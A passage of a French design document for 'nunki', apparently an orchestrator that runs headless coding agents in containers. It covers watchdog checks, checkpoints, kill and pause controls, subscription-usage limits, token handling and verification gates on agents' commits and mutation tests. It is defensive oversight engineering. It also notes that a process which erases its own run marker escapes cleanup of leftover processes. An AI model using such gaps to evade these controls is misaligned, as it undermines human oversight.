- **Ce qu'un run laisse derrière lui est arrêté, en confort.** L'enveloppe
  d'un run marque chacun de ses processus de `NUNKI_RUN=<session>`. Quand
  `verify` relit un run fini, tout processus du conteneur qui porte encore
  cette marque reçoit TERM, puis KILL quelques secondes après, et c'est dit
  comme une étape (`LeftBehind`). C'est un confort, pas une garde : un
  processus qui efface son propre environnement n'est pas trouvé.
- **Deux niveaux de contrôle pendant un run**, et ce qui les distingue :
  - **toutes les 15 minutes, la vie et le progrès**, par les signaux seuls,
    sans rien demander à l'agent — le processus est vivant, le flux du harnais
    a produit de nouveaux événements, l'arbre ou le journal a changé, les
    appels d'outil ne se répètent pas à l'identique. Silencieux, sans coût
    pour l'agent ;
  - **toutes les 45 minutes, le checkpoint**, le protocole hérité : l'agent a
    pour consigne d'écrire à ce rythme un bloc `ÉTAT DE REPRISE` dans son
    journal (commit courant, étape du lot, prochaine action, et **ce qu'il
    attend s'il attend** — une compilation, un run long — avec l'heure et la
    durée prévue). Le HQ lit ce bloc. Présent et cohérent avec les signaux :
    le lot continue. Absent mais du progrès : le lot continue, la consigne est
    rappelée au run suivant. Absent **et** aucun signal depuis le dernier
    contrôle : on entre dans le cas bloqué.
- **Le kill switch, seulement sur un blocage constaté.** Trois contrôles de
  quinze minutes sans aucun changement, ou une répétition du même appel
  d'outil au-delà d'un seuil, ou un processus mort ou muet : `nunki` arrête le
  run, le classe **tentative échouée du lot**, écrit le constat dans le
  journal, et relance une tentative avec ce constat en consigne. Un lot a
  droit à **N tentatives**, trois par défaut ; au-delà, la mission s'arrête et
  remonte à l'humain avec les journaux des tentatives côte à côte. Réserve
  dite : « aucun changement » est une heuristique, et un agent qui attend une
  compilation longue ne produit rien pendant plusieurs minutes — d'où le seuil
  à trois contrôles, et l'attente déclarée au checkpoint, qui lève
  l'ambiguïté quand le bloc est là.
- **Un garde-fou humain sur la durée, pas un couperet.** Au-delà d'une durée
  très large sur un même lot avec du progrès — huit heures par défaut — le HQ
  ne tue pas : il remonte à l'humain que le lot dure, et continue en
  attendant sa réponse.
- **Les causes du harnais restent à part.** Quota, jeton expiré, réseau,
  plantage du harnais : le run est rejoué sans consommer de tentative, avec
  une attente croissante entre deux essais et un plafond d'attente au-delà
  duquel `nunki` s'arrête et remonte à l'humain, plutôt que d'attendre une nuit
  sur un jeton révoqué. Les attentes : 2, 4, 8, 16, 32
  minutes, puis une heure à chaque fois ; **six heures** comptées depuis la
  première panne d'affilée (`harness_wait_hours`, dans les bornes), assez
  pour qu'une fenêtre d'abonnement vidée la nuit se rouvre et que `nunki`
  reprenne seul. Au-delà, `nunki` pose sur la mission la même retenue que
  `nunki mission stop`, à son nom et avec la raison, et `nunki mission resume` la
  lève. Une panne d'authentification (401, session déconnectée) va à
  l'humain **tout de suite** : aucune attente ne répare un jeton, et c'est
  l'adaptateur qui la reconnaît, là où le code d'état est encore lisible.
  `nunki verify` ne dort pas — il lance et rend la main : l'attente est un « pas
  avant » écrit dans l'état de la mission et respecté au site de lancement ;
  c'est le moniteur de la mission (plus bas) qui rappelle `verify` à
  l'échéance. Un run que le harnais a porté jusqu'au bout remet
  le compte à zéro, `resume` aussi. Aujourd'hui seuls les runs que `nunki` relit
  — intégrateur et sécurité — y passent : la fin d'un run du codeur n'est
  pas encore relue par `nunki`.
- **La consommation de l'abonnement se mesure par ses deux fenêtres.**
  Un abonnement est borné à la fois sur
  cinq heures et sur la semaine, et le harnais qui le sait le dit : Claude
  Code écrit dans le flux de chaque run un `rate_limit_event` qui porte
  l'utilisation des deux fenêtres et l'heure de leur remise à zéro (mesuré
  sur v2.1.266, émis quand l'utilisation bouge). Le lire est le travail de
  l'**adaptateur du harnais du rôle**, pas de l'agent — l'agent ne voit pas
  ces chiffres, et les écrire lui coûterait des tokens — ni du superviseur :
  le flux d'un run est celui du jeton qui l'a lancé, si bien qu'un codeur sur
  Codex et un superviseur sur Claude, ou deux jetons, font deux mesures
  justes. `nunki` garde la dernière mesure **par compte**, dans
  `~/.nunki/usage/<compte>.json` que le superviseur relit, et `nunki mission
  status` l'affiche, ou dit « non mesuré » — jamais zéro — quand le harnais
  ne la rend pas. Mesurée chaque fois que `nunki` lit un run (`verify` à la
  relecture, le moniteur et `watch` pendant qu'il tourne) et jugée **avant chaque
  lancement** : au-delà de **90 % des cinq heures** ou de **80 % de la
  semaine** (`five_hour_stop_percent`, `weekly_stop_percent`, dans les
  bornes), `nunki` ne lance rien avant la remise à zéro de la fenêtre, puis
  reprend seul — une attente, pas une retenue. Entre deux lectures la
  dernière mesure vaut, et ce qu'une autre session consomme sur le même
  compte n'apparaît qu'à la lecture suivante. Un run **en cours** au-delà du
  seuil reçoit la fin de tour propre (SIGINT, comme `stop --now`) du moniteur de
  la mission chaque minute, de `nunki verify` quand il le trouve encore actif,
  ou de `nunki mission watch` ; la mission est marquée, pas retenue, et la relecture de ce
  run ne coûte **aucune tentative** et ne compte pas comme une panne du
  harnais — c'est la marque qui en décide, pas le journal, car ce qu'un
  harnais écrit après un tour interrompu n'a pas été mesuré ; un verdict
  écrit avant la fin du tour tient. Le codeur y est soumis comme les autres
  rôles : son tour épargné est relu sans juger l'arbre, puis relancé dans la
  même session.
- **Chaque mission a son moniteur.** `nunki`
  n'a pas de service système, et un verbe rend la main ; ce qui surveille un
  run la nuit et relance après une attente est donc un processus à part, un
  par mission : `nunki mission monitor <id>`, verbe interne jamais tapé, lancé
  par `nunki mission start`, `nunki verify`, `nunki mission resume` et
  `nunki mission retry` dès qu'il y a un
  run à surveiller ou une attente qui finira seule, détaché du terminal
  (`nohup`, son propre groupe de processus) pour lui survivre, et relancé par
  le prochain de ces verbes s'il est mort (un redémarrage). Chaque minute
  pendant un run, il mesure les deux fenêtres et arrête le run au seuil ;
  sans run, il appelle `verify` — qui relit, attend ou relance — puis dort
  jusqu'à la prochaine échéance connue (attente du harnais, remise à zéro
  d'une fenêtre). Ce sommeil prend fin plus tôt dès que l'état de la mission
  est écrit — un `verify` tapé entre-temps a pu lancer un run — ou que
  l'attente ne tient plus, relue chaque minute. Il relit `nunki.yaml` à
  chaque tour, comme un verbe tapé à ce moment : une mission basculée sur un
  autre compte (plus bas) repart dans la minute, sans attendre la remise à
  zéro de l'ancien, et sans que personne tape `verify`. Un `nunki.yaml`
  illisible ne l'arrête pas : il garde la dernière copie lue et le dit dans
  son journal. Il prend le verrou du slot au nom de `nunki mission monitor`,
  si bien qu'un `nunki verify` tapé pendant ce temps dit qui le tient ; un
  verrou pris est un humain qui conduit, et le moniteur attend son tour. Il
  s'arrête dès que la mission attend un humain ou n'a plus rien que `nunki`
  sache lancer — vérifiée, remise à l'humain, retenue, ou constats de sécurité
  à trancher. `nunki
  mission status` dit s'il veille ; `HQ_NO_MONITOR` dans l'environnement le
  coupe, pour qui conduit à la main. Son pid et son journal sont sous
  `monitors/` dans le HQ, et seul le binaire `nunki` peut en lancer un.
- **« Bloqué sur une permission » n'existe plus.** Sans interface, ce qui
  aurait demandé est refusé — la règle « refuser est sûr » tenue par
  construction, aux drapeaux près du tableau ci-dessus.

Fenêtre de checkpoint, cadence de contrôle, tentatives par lot, plafond
d'attente du harnais, seuil
d'immobilité, garde-fou de durée : cinq paramètres de `nunki.yaml`, l'en-tête de
mission prime. Les valeurs par défaut (45, 15, 3, 3 contrôles, 8 h) sont
héritées de sessions interactives ; en mode sans interface un lot bien
découpé finit souvent avant, et elles se règlent à l'usage.

**Les trois gestes de l'humain sur un agent.** Ils s'appliquent au **conteneur**, pas à
un hook que l'agent pourrait ne pas voir, et ils **passent toujours**, verrou
de slot ou pas, depuis n'importe quel terminal — si la session HQ est morte,
l'humain les tape lui-même.

| verbe | ce qu'il fait | ce que l'agent en voit |
|---|---|---|
| `nunki mission pause` / `resume` | **gèle** les conteneurs du slot — l'agent, sa preuve et le pare-feu qu'ils partagent —, tels quels, au milieu de ce qu'ils font ; `resume` les dégèle exactement là. Une campagne gelée est relue en vol, jamais en retard ; dégelée, son délai compte le temps gelé | rien : le processus est suspendu par le moteur de conteneurs, aucun état n'est perdu ; un appel réseau en cours vers l'API du modèle peut expirer pendant un long gel, et le harnais le rejoue |
| `nunki mission stop --because <pourquoi>` | **arrêt propre** : `nunki` ne relancera aucun run ; le run en cours finit son lot, ou s'interrompt tout de suite avec `--now` par le signal qui termine le tour proprement, pour que l'agent écrive son état de reprise — l'ancien fichier `STOP` | sans `--now`, il finit son lot ; avec, son tour est interrompu proprement |
| `nunki mission kill` | **frein d'urgence** : le conteneur est tué immédiatement, rien n'est attendu — l'ancien `AGENT_STOP` | rien, il n'existe plus |

**Un conteneur gelé n'est pas un conteneur qui tourne.** Sur Docker 28, un
conteneur en
pause répond `Running=true Paused=true`, donc un adaptateur qui ne lit que
`.State.Running` rapporte un agent gelé comme un agent au travail — et un
contrôle d'immobilité lirait ça comme un agent qui a cessé de penser. Pire :
`exec` dans un conteneur en pause est **refusé d'emblée** (« Container … is
paused, unpause the container before exec »), donc la sonde qui répond
d'habitude ne peut pas répondre, et son refus arriverait comme « je ne sais
pas » — un silence sur un état parfaitement connu. La vivacité a donc un mot
pour ça, de bout en bout : `Liveness::Paused`, `Presence::Paused`,
`RunState::Paused`. C'est la doctrine d'AGENTS.md § 4 appliquée une fois de
plus : un contrôle qui ne peut pas dire « je ne sais pas » ment, et un
contrôle qui n'a pas de mot pour « gelé » ment aussi.

`pause` et `stop` laissent le dossier de mission intact et reprenable ; après
un `kill`, le lot en cours est une tentative échouée et la relance repart du
dernier état de reprise écrit.

**`stop` dit deux choses, et la première est inconditionnelle.** Toujours,
la mission est **retenue** : `nunki` ne lance plus aucun run pour elle, **ni
aucune campagne de mutation** — jusqu'à une heure de travail dans le
conteneur du slot, que le moniteur et `verify` lanceraient sinon d'eux-mêmes
pour la porte 7 (mesuré, #166 : retenue, la mission en relançait une au tic
suivant). `nunki mission mutants`, qu'un humain tape par son nom, en lance
toujours une. C'est une
écriture dans l'état, pas un signal — l'ancien fichier `STOP` était un
marqueur et pas un geste, et une mission peut être retenue **entre deux
runs**, quand il n'y a précisément aucun processus à interrompre. `--now`
choisit seulement le sort du run déjà lancé : sans lui il finit son lot, avec
lui son tour est interrompu proprement. La retenue n'est **pas une étape** du
flux : une mission retenue n'est ni abandonnée (`end` dit ça) ni finie, et le
flux est exactement où il était quand on la lève. **Une retenue porte sa
raison** : `stop` exige `--because`, et la raison paraît partout où la
retenue était déjà montrée — `status`, `watch`, `wait`, `verify`, la ligne
du moniteur — et au `resume`. Une mission retenue sans raison est une
mission que la session suivante relance sans savoir pourquoi elle dormait.

**C'est `resume` qui la lève** — le même verbe que celui qui dégèle un
conteneur, parce que pour la main qui le tape c'est une seule chose : la
mission était retenue, elle ne l'est plus. Ce verbe n'a pas besoin d'un run,
justement parce qu'une mission retenue entre deux runs n'en a pas.

`say` change de sens avec le run : il n'y a pas de canal pendant un run. Une
consigne est déposée dans `FOLLOWUP_HQ.md` et lue au run suivant ; si elle
presse, `stop --now` termine le run en cours proprement et la relance la
porte.

Ce que ça coûte : plus d'écran à regarder par curiosité (`nunki logs` le rend en
lisant la sortie ; **c'est l'adaptateur de harnais qui rend son propre flux**
— `nunki` ne parse aucun format de run, la forme du flux appartient au harnais —
et deux règles de rendu : une ligne que `nunki` **ne sait pas lire** est
gardée et marquée, parce qu'un log rendu en jetant l'inattendu cache
précisément le run qui a mal tourné ; et une ligne qu'il **sait lire et
choisit de ne pas montrer** — les événements de progression, par exemple —
est comptée et dite une fois, parce que « je n'ai pas su lire » et « j'ai lu
et ça ne vaut pas une ligne » sont deux faits différents), et une connexion sans interface par harnais, avec un geste
humain une fois par an pour Claude Code, à ranger là où `provision()` monte
le volume du harnais — un jeton révoqué arrête tous les slots d'un coup.

**L'abonnement, et rien d'autre.** Les agents Claude Code se connectent avec le **jeton de longue durée de
l'abonnement** (`claude setup-token`), jamais avec une clé d'API. Ce que ça
engage pour l'adaptateur, et qu'il doit tenir explicitement :

- **pas de `--bare`**, aujourd'hui ni quand il deviendra le défaut du mode
  sans interface : `--bare` ignore le jeton d'abonnement et saute
  `CLAUDE.md`. L'adaptateur lance `claude -p` sans lui, et le jour où le
  défaut change, il passe le drapeau inverse. Les tests d'intégration de
  l'adaptateur vérifient ce comportement contre la version installée de la
  CLI, pour que le changement ne passe pas en silence ;
- les règles du projet sont lues comme prévu en 4.1 : `AGENTS.md`, par le
  lien du répertoire où le harnais démarre, et aucun `CLAUDE.md` de
  l'arbre ; le contrat de `nunki` arrive, lui, par
  `--append-system-prompt-file`, qui porte le prompt de rôle ;
- la consommation des agents est prise sur la **fenêtre de l'abonnement**,
  partagée avec la session HQ ; le plafond par mission de la section 7 se
  compte en tokens et en runs, pas en argent, et un quota atteint est une
  cause du harnais (attente croissante, puis l'humain) ;
- l'option d'une clé d'API n'existe pas dans `nunki`. Si elle devient nécessaire
  un jour — plusieurs slots qui saturent la fenêtre, un projet d'équipe —
  c'est une décision à reprendre, pas une case à cocher.

**`nunki` sait à qui il rend la main.** Une mission finit par rendre quelque
chose à quelqu'un — un arbitrage, un verdict à accepter, un push à autoriser —
et « en attente de l'humain » cesse de suffire dès qu'ils sont deux. Un
arbitrage pour l'un n'est pas un arbitrage pour l'autre.

- L'identité vient de l'endroit le moins surprenant qui en ait une :
  `~/.nunki/me.yaml`, puis `git config user.name` dans le projet, puis le
  nom de compte de la machine. **D'où vient le nom est conservé** : un nom
  déclaré est une affirmation, un nom pris à `$USER` est une supposition, et
  `nunki check` le dit ainsi.
- **Un `me.yaml` qui existe et ne se lit pas ne nomme personne**, et aucune
  autre source ne répond à sa place : l'humain a dit qui il est, et le nom de
  git ou du compte serait celui de quelqu'un d'autre. `nunki check` le dit en
  rouge, avec le fichier et la raison ; `nunki whoami` échoue ; et
  `nunki mission new` sans `--for` refuse plutôt que de cadrer une mission
  sans arbitre. Un fichier absent reste « rien de déclaré », et la source
  suivante répond.
- **Rien n'est inventé.** Sans aucune source, `nunki` dit qu'il ne sait pas
  plutôt que d'écrire « l'humain » comme s'il s'agissait d'un nom.
- L'en-tête de mission porte **`arbiter`** : qui tranche quand elle revient
  avec une question. Il vaut par défaut celui qui a cadré la mission, se
  force avec `nunki mission new --for <nom>`, et se **fige avec le reste de
  l'en-tête**. `FOLLOWUP_HQ.md` est adressé à cette personne par son nom.
- `nunki whoami` dit qui `nunki` croit avoir en face, et d'où il le tient.

**Plusieurs comptes, et la mission choisit.** Un humain peut détenir
plusieurs abonnements, chez un ou plusieurs fournisseurs, et doit pouvoir dire
quelle mission dépense lequel. Donc :

- les comptes vivent dans `~/.nunki/accounts.yaml`, **à côté des homes de projet et hors
  de tout dépôt** — un compte appartient à l'humain, pas à un projet, et deux
  projets partagent les mêmes abonnements. Les jetons sont dans des fichiers
  à part, un par compte, pour que l'index se lise sans lire les secrets ;
- chaque compte déclare **quel harnais il authentifie**. Un abonnement OpenAI
  n'authentifie pas Claude Code, et le passer quand même échouerait dans un
  conteneur avec personne pour lire l'erreur : `nunki` refuse avant de lever
  quoi que ce soit ;
- le choix se fait par ordre de précision — l'en-tête de la mission, puis
  `nunki.yaml`, puis le `default:` de l'index ; et **quand il n'existe qu'un
  compte, c'est la réponse et non une question** ;
- un compte que l'en-tête nomme est **figé avec lui**. Quand l'en-tête n'en
  nomme aucun — le cas par défaut, `mission new` ne l'écrit qu'avec
  `--account` —, chaque lancement reprend `nunki.yaml`, puis le `default:`.
  Qui détient plusieurs abonnements peut donc **basculer une mission d'un
  compte à l'autre entre deux runs**, sans attendre la remise à zéro de la
  fenêtre du premier : il change `account:` dans `nunki.yaml`, et le
  lancement suivant, de `verify` comme du moniteur, part sur le nouveau. Un
  run en cours garde le compte qui l'a lancé : c'est son jeton qu'il
  dépense, et sa mesure est rangée sous ce compte. La bascule lève l'attente
  d'une fenêtre, pas celle du harnais : un 429 attend son délai, quel que
  soit le compte ;
- **quel nom de variable porte le jeton est la connaissance du harnais**, pas
  celle du moteur : l'adaptateur le déclare (`token_env`), et `nunki` ne connaît
  que le nom du compte ;
- **le jeton n'est écrit dans aucun fichier** que `nunki` produit. Ni dans le
  profil : c'est le fichier qu'on lit pour comprendre un slot, et le lire
  en partie a imprimé le jeton dans la transcription d'une session (#170).
  Ni sur la ligne de commande du moteur, que tout utilisateur de la machine
  lit avec `ps`. Il entre au seul `exec` qui en a besoin, celui qui lance le
  harnais : la ligne dit `-e <nom>` sans valeur, et la valeur est dans
  l'environnement du client que `nunki` lance, d'où Compose la prend —
  mesuré avec Compose v5.5.0, et un nom que le client ne porte pas laisse la
  variable absente dans le conteneur, pas vide. Il n'est pas non plus dans
  la configuration du conteneur : `docker inspect` ne le montre pas, et une
  porte ou une campagne, lancées par d'autres `exec`, ne le reçoivent pas.
  Ce que cela ne tient pas, dit honnêtement : le harnais lit son jeton dans
  son environnement et nulle part ailleurs — Claude Code n'offre ni fichier
  ni descripteur pour `CLAUDE_CODE_OAUTH_TOKEN`, et `apiKeyHelper` sert une
  clé d'API —, donc ce que l'agent lance en hérite. Un profil écrit par un
  `nunki` plus ancien le porte encore jusqu'au lancement suivant, qui le
  réécrit.

`nunki check` vérifie que le compte nommé existe, qu'il authentifie bien le
harnais du projet, que son fichier est hors du dépôt et qu'il n'est pas
lisible par d'autres. `nunki account list` dit ce qui est déclaré et ce qui est
prêt.

Un adaptateur est jetable. Le jour où le harnais change d'affichage ou de
mécanisme, on réécrit l'adaptateur, pas la méthode. Le premier adaptateur est
Claude Code, parce que c'est celui qui existe ; le second est ce qui prouvera
que la frontière tient. Un adaptateur **factice**, qui répond des états
connus sans conteneur, sert aux tests du moteur.

### 4.4 Les portes de vérification

Déterministes. Les portes 1 à 4 sont jouées **à la fin de chaque run**, pas
seulement à la vérification finale : une porte de périmètre qui ne tombe
qu'à la vérification finale perd une mission de six heures pour une écriture
interdite au premier lot. La porte 8 aussi, pour la même raison et parce qu'elle est bon marché :
un avis introduit au premier lot ne doit pas être trouvé au cinquième. Les
portes 5 à 7 sont jouées à la vérification finale, quand le codeur a fini son
dernier lot. La première rouge arrête tout.

1. arbre propre — jugé **octet par octet** par `nunki` : chaque fichier suivi
   est haché sans filtre, attribut ni conversion et comparé à l'id de l'arbre
   de `HEAD` résolu dans le miroir, mode et type compris, au travers d'un
   index reconstruit à chaque appel et sans information `stat`. Ni l'index
   du slot, ni son `info/exclude`, ni sa configuration, ni aucun
   `.gitattributes` n'entrent dans la réponse ; un projet qui compte sur une
   conversion à l'extraction (`text`, `eol`, `ident`) s'y lit « pas propre ».
   Elle ne voit pas les fichiers ignorés, ni ceux qui s'ignorent eux-mêmes :
   ils n'atteignent aucun autre rôle ni aucune autre mission, l'arbre étant
   passé à son commit à chaque changement de rôle, et les portes rejouent
   sur une copie propre de `HEAD` ;
2. branche non protégée et en avance sur sa base — le `HEAD` du slot est la
   branche de la mission (un `HEAD` détaché ou sur une autre branche est
   refusé), et la base, pour cette porte comme pour les portes 4, 7 et 8, est
   celle que l'hôte a enregistrée (`refs/nunki/origin/<base>`), jamais une ref
   du slot ; sans cet enregistrement, la porte échoue et le dit. Si la base a avancé
   pendant la vérification, la branche n'est **jamais rebasée par un agent** :
   `nunki push` pousse telle quelle et la pull request porte le conflit, que
   l'humain résout ;
3. le bloc `ÉTAT DE REPRISE` en tête du journal nomme `HEAD` ;
4. périmètre respecté, **sur le diff base..HEAD et commit par commit** (un
   commit interdit puis reverté laisse un arbre propre et une histoire
   sale) : chemins protégés du projet ; zone de tests de la stack pour une
   mission de tests ; et pour l'intégrateur, « câblage » **défini
   mécaniquement** comme la liste de chemins que sa `MISSION.md` déclare
   (configuration, tests système, migrations, fichiers d'infrastructure) —
   tout commit hors de cette liste est hors périmètre. **Le fichier de
   services du projet est refusé à l'un comme à l'autre**, par son chemin
   exact, avant que la liste de câblage soit lue : il est à l'humain, et le
   profil système le lève tel que la base le porte (4.2, règle 1). Le
   modifier, le supprimer ou le renommer est hors périmètre, même si le
   câblage le nomme ; un commit qui le reverte ne suffit pas, et la
   modification se propose dans `PR.md` ;
5. livrable présent (`PR.md`) ;
6. batterie verte — absente ou non exécutable, la porte **échoue**, elle ne
   saute pas ;
7. **mutation** : **une campagne par mission**, jouée sur ce que la branche
   a changé, puis **une contre-épreuve** au `HEAD` final (plus bas, « Une
   campagne, puis une contre-épreuve »). **Pas de seuil** au niveau
   `critical` : la porte est verte quand **chaque survivant a reçu une des
   trois issues** — tué par un test nommé, reconnu comme bug et figé dans un
   test, ou démontré équivalent en une phrase.

   **Le niveau d'exigence règle cette porte.** Au niveau `prototype`, elle ne
   s'applique pas et aucune campagne n'est due. Au niveau `standard`, elle est
   verte quand la part de mutants tués (essayés moins les survivants restés
   sans issue, rapportés aux essayés) atteint `mutation_threshold` ; les
   survivants sans issue sont comptés dans sa note, sans la rendre rouge. Une
   campagne qui ne donne pas son compte, ou un compte inférieur à ses
   survivants, est jugée comme au niveau `critical` ; une campagne qui n'a
   rien trouvé à muter passe.

   **Une campagne qui n'a rien mesuré n'est jamais verte**, à aucun niveau.
   La ligne de fin n'est écrite que si le statut de l'outil dit que la
   campagne est allée au bout, et **une seule** est acceptée : un journal qui
   en porte deux est refusé. Quand la stack sait compter sur les lignes
   changées, cette ligne porte ses comptes,
   `{"campaign":"done","tried":N,"found":M}`, tirés des résultats de l'outil,
   mutants non viables exclus ; `found > 0` avec `tried = 0` n'est pas une
   mesure : rien n'est enregistré et la porte est rouge avec la cause. Une
   stack qui ne sait compter que sur des fichiers entiers ne donne pas de
   compte (sauf `tried` 0 quand rien n'est mutable), et le niveau `standard`
   y est jugé comme `critical` : un seuil sur des fichiers entiers laisserait
   un fichier déjà bien testé cacher des lignes nouvelles non testées.
   La campagne Rust ne lit **aucune configuration de l'arbre qu'elle mute**
   (`cargo mutants --no-config`).

   **Une campagne ne perd pas un survivant qu'elle a trouvé.** La ligne de
   fin peut porter un compte de plus, `"missed":K` : le nombre de survivants
   que l'outil a rapportés. Il vient **du compte que l'outil tient lui-même**,
   jamais des lignes que le script imprime ni de celles qu'il a lues pour les
   imprimer : un compte tiré des mêmes lignes s'accorde toujours avec elles.
   Quand il est là, `nunki` le compare aux lignes de survivants qu'il a lues,
   et une campagne où les deux diffèrent, **dans un sens ou dans l'autre**,
   n'a pas mesuré : moins de lignes, c'est un survivant perdu ; plus, c'est
   une ligne que quelque chose d'autre a écrite. Elle prend le chemin de la
   campagne qui n'a rien mesuré : rien n'est enregistré, la porte 7 est rouge
   avec les deux nombres, et `nunki push` n'a rien pour répondre. Sans ce
   compte, la ligne est lue comme avant. Sur plusieurs stacks, chaque compte
   est comparé aux lignes de sa propre stack avant d'être additionné :
   comparées seulement dans la somme, une ligne perdue ici et une ligne en
   trop là s'annuleraient.

   Mesuré avec cargo-mutants 27.1.0 et le script déposé jusque-là, qui
   échappait ses lignes JSON à la main et lisait `missed.txt`, un mutant par
   ligne. Un crate d'exemple portait deux fichiers atteints par `#[path]`,
   l'un avec une tabulation dans son nom, l'autre avec un saut de ligne, cinq
   mutants chacun, sans test. L'outil rapportait **10 survivants**. Les cinq
   lignes de la tabulation n'étaient pas du JSON et étaient écartées en
   silence ; le saut de ligne coupait chacun des cinq autres en deux lignes
   valides. `nunki` lisait donc 10 survivants, **dont aucun n'était un de
   ceux de l'outil** : la perte et la coupure s'annulaient, et c'est pourquoi
   le compte ne peut pas venir des lignes. Avec la seule tabulation, aucun
   survivant n'était lu, et la porte 7 du niveau `standard` passait.

   **Les lignes changées, pas les fichiers entiers.** C'est la règle de la
   porte 8 : **ce qui est nouveau depuis la base appartient à la mission, ce
   qui préexiste appartient au projet.** Une
   campagne sur les fichiers entiers fait répondre le codeur de tout
   l'historique de chaque fichier qu'il touche : mesuré sur un vrai dépôt, une
   correction d'une quarantaine de lignes dans un fichier de 1 900 lignes
   donnait **505 mutants** sur les fichiers touchés, contre **42** sur les
   lignes changées. La campagne dépassait son délai, et le codeur aurait écrit
   des tests pour du code qu'il n'avait pas écrit.

   `nunki` passe à `mutation.sh` le **point de fourche** de la branche dans la
   variable `NUNKI_BASE` — un commit, jamais un nom, pour la raison que donne
   la porte 8 : la copie propre de `HEAD` ne porte aucune branche, et le point
   de fourche y est par construction. Une variable plutôt qu'un argument, pour
   que le `mutation.sh` qu'un projet a réécrit, qui lit
   `<campaign-id> <path>...`, continue de marcher tel quel. La stack restreint
   sa campagne au diff depuis ce commit quand elle le sait, avec sa limite,
   écrite :

   - **Rust** : `cargo-mutants --in-diff`, qui ne garde que les mutants que
     le diff atteint.
   - **Python** : mutmut n'a aucun mode diff (lu jusqu'à 3.8.1). Le script ne
     fait tester que les fonctions et les méthodes qui portent une ligne
     changée, décorateurs compris, par les motifs de noms de mutmut
     (`<module>.x_<fonction>__mutmut_*`,
     `<module>.xǁ<Classe>ǁ<méthode>__mutmut_*`), et ne compte et ne rapporte
     que les mutants dont le changement atteint une ligne changée ; les
     autres mutants de ces fonctions tournent sans compter. Un mutant qu'il
     ne sait pas placer, ou dont il ne connaît pas l'étendue, compte. Il
     trouve les fonctions en lisant la source avec l'interpréteur du projet,
     celles que mutmut mute — celles du module et les méthodes de ses
     classes, rien d'autre (lu dans le code de mutmut) — et un mutant d'une
     fonction qu'il n'y trouve pas fait une campagne qui n'a rien mesuré. La
     ligne d'un mutant vient de `get_diff_for_mutant`, une fonction interne
     de mutmut et non une interface : le script échoue fermé sans elle, et
     `# nunki-tool-version` lie les comptes à la version qui les a donnés.
     Mesuré sur mutmut 3.8.0, sur une branche qui changeait une fonction et
     une méthode : 13 mutants testés sur les 51 du fichier, 6 comptés, et
     des 3 survivants les 2 des lignes changées rapportés ; avec un point de
     fourche plus ancien, qui rend changée la ligne du troisième, il l'est
     aussi. Les motifs de deux fonctions donnent les mêmes survivants et les
     mêmes verdicts que la campagne entière, sans prendre la fonction au nom
     voisin (`matching_lines_all` pour `matching_lines`), et la
     correspondance place 4 704 mutants en 5,5 s, aucun sans ligne. **Le
     cache `mutants/` est vidé avant chaque campagne** : gardé, il a rendu
     survivant un mutant que la campagne à froid rendait tué, parce qu'un
     changement de source faisait atteindre sa fonction par un test de plus.
     Un hunk qui ne fait que supprimer ne laisse aucune ligne changée : la
     fonction qui a perdu ces lignes n'est mutée que si une autre des siennes
     a changé. Non vérifié : une classe dans une classe, et si mutmut mute un
     décorateur.
   - **Next.js** : Stryker prend des étendues de lignes,
     `<fichier>:<début>-<fin>`. Le script lui en donne une par suite de
     lignes que le diff ajoute, toutes dans un seul `--mutate` séparées par
     des virgules ; un hunk qui ne fait que supprimer n'en donne aucune, et
     une source que la branche a supprimée n'est pas confiée à Stryker.
     **Limite, plus étroite que celle de Rust** : Stryker ne garde qu'un
     mutant **entièrement** dans une étendue (lu dans son code,
     `locationIncluded`, et mesuré : la ligne 12 changée, le bloc qu'elle
     ouvre, des lignes 12 à 14, n'a pas été muté). Un bloc ou le corps d'une
     fonction remplacé, qui déborde des lignes changées, n'est pas mesuré, là
     où `--in-diff` garde un mutant que le diff atteint. Le script ne compte
     et ne rapporte que les mutants dont les lignes atteignent une ligne
     changée — Stryker n'en fait pas d'autres, mais le compte ne dépend pas
     de la façon dont l'outil choisit ses mutants — et un mutant dont le
     rapport ne donne pas les lignes compte. Les comptes viennent des
     statuts du rapport : essayés, `Killed`, `Timeout`, `Survived` et
     `NoCoverage` ; trouvés, les mêmes et `Pending` ; ni l'un ni l'autre,
     `CompileError` et `RuntimeError`, que Stryker dit invalides, et
     `Ignored`, comme les non viables de cargo-mutants. Compter `NoCoverage`
     parmi les essayés est un choix, écrit : cargo-mutants n'a pas cet état.
     Un rapport qui porte un fichier que le script n'a pas confié à Stryker
     est une campagne qui n'a rien mesuré. Mesuré sur Stryker 10.0.0, sur
     une branche qui changeait une ligne d'un fichier et en ajoutait trois à
     un autre : 14 mutants comptés, là où les deux fichiers entiers en
     portent 55, chacun avec le statut que lui donnait la campagne sur les
     fichiers entiers ; plusieurs étendues et deux fichiers dans une valeur
     en donnent l'union. Un même bloc est revenu `NoCoverage` de la campagne
     sur son fichier entier et `Survived` d'une étendue sur sa fonction, deux
     formes de survivant : la description d'un survivant ne porte donc pas
     son statut, qui changerait la clé de report d'une mesure à l'autre.
     **Le mode incrémental de Stryker n'est jamais pris** : allumé par la
     configuration du projet, son fichier gardé, une campagne sur deux
     étendues a rapporté les 55 mutants des deux fichiers, avec les statuts
     d'une campagne d'avant. Le script donne à Stryker un fichier
     incrémental que rien n'a écrit, hors de l'arbre, et la même campagne a
     rapporté ses 14. Non vérifié : `CompileError`, `RuntimeError` et
     `Timeout`, que le projet d'essai n'a jamais produits, et la durée sur un
     projet réel.

   Un diff qui n'atteint aucun mutant — un commentaire, un test — est
   une campagne sans survivant, pas une campagne qui n'a pas pu tourner : les
   deux ne laissent aucun `mutants.out`, et seul le statut de l'outil les
   distingue (mesuré sur cargo-mutants 27.1.0 : 0 pour l'une, 1 pour un crate
   qui ne se lit pas). Une base que la copie ne sait pas lire est une campagne
   qui n'a pas pu tourner, dite comme telle, jamais un repli silencieux sur les
   fichiers entiers.

   L'empreinte reste celle des fichiers touchés : une base qui bouge sans
   changer un fichier touché laisse leur diff identique, et une base qui les
   change change leur contenu après le rebase.

   **Le script de campagne, mesuré contre le vrai outil.** Un bouchon qui
   imprime une ligne JSON ne montre rien de ce qui suit ; seule l'exécution
   contre le vrai outil (cargo-mutants 27.1.0) le montre :

   - **`--output DIR` écrit dans `DIR/mutants.out/`**, pas dans `DIR`. Le
     script qui lit les résultats dans `DIR` ne trouve rien et sort en
     erreur : **toutes** les campagnes échouent ;
   - **`--output` ne crée pas le répertoire parent**. Une copie propre de
     `HEAD` jamais compilée n'a pas de `target/` — et c'est exactement là que
     la porte 7 tourne ;
